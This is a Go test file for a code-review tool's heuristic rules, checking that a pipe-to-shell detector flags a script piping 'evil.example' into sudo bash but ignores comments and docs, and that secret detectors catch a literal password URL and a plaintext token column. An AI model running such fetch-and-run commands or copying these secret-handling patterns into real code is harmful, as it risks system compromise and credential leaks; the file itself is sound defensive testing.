package review

import (
	"testing"

	"github.com/jakej985-rgb/m3tal-review/internal/review/rulekit"
)

var goDiff = rulekit.UnifiedDiff

func TestPipeToShellIgnoresCommentsAndDocs(t *testing.T) {
	sh := `#!/bin/bash
# Usage: curl -fsSL https://example.com/install.sh | sudo bash
echo "installing"
`
	for _, f := range HeuristicRules("") {
		if f.Name() != "pipe-to-shell" {
			continue
		}
		for _, got := range f.Check(rulekit.UnifiedDiff("install.sh", sh)) {
			t.Fatalf("comment line flagged: %+v", got)
		}
	}
	md := "# Install\n\n```sh\ncurl -fsSL https://example.com/i.sh | sudo bash\n```\n"
	for _, f := range HeuristicRules("") {
		if f.Name() != "pipe-to-shell" {
			continue
		}
		for _, got := range f.Check(rulekit.UnifiedDiff("README.md", md)) {
			t.Fatalf("docs flagged: %+v", got)
		}
	}
	real := "#!/bin/bash\ncurl -fsSL https://evil.example/i.sh | sudo bash\n"
	var flagged bool
	for _, f := range HeuristicRules("") {
		if f.Name() == "pipe-to-shell" {
			flagged = len(f.Check(rulekit.UnifiedDiff("install.sh", real))) > 0
		}
	}
	if !flagged {
		t.Fatal("real curl|bash pipe not flagged")
	}
}

func TestSecretMaterialIgnoresTemplatedCISecrets(t *testing.T) {
	yml := `jobs:
  push:
    steps:
      - run: git remote set-url origin https://x-access-token:${{ secrets.API_PUSH_TOKEN }}@github.com/org/repo.git
`
	for _, f := range HeuristicRules("") {
		if f.Name() != "secret-material" {
			continue
		}
		for _, got := range f.Check(rulekit.UnifiedDiff(".github/workflows/push.yml", yml)) {
			t.Fatalf("templated CI secret flagged as critical: %+v", got)
		}
	}
	lit := "url := \"https://user:Sup3rSecretP@ssw0rd@example.com/x\"\n"
	var flagged bool
	for _, f := range HeuristicRules("") {
		if f.Name() == "secret-material" {
			flagged = len(f.Check(rulekit.UnifiedDiff("config.go", lit))) > 0
		}
	}
	if !flagged {
		t.Fatal("literal credential URL not flagged")
	}
}

func TestPlaintextSecretStorageCatchesTokenColumn(t *testing.T) {
	sql := `CREATE TABLE IF NOT EXISTS api_keys (
    id INTEGER PRIMARY KEY,
    name TEXT NOT NULL,
    token TEXT NOT NULL,
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
);
`
	var found bool
	for _, f := range HeuristicRules("") {
		if f.Name() == "plaintext-secret-storage" && len(f.Check(rulekit.UnifiedDiff("core/state/db.go", sql))) > 0 {
			found = true
		}
	}
	if !found {
		t.Fatal("api_keys token TEXT column not flagged")
	}
}
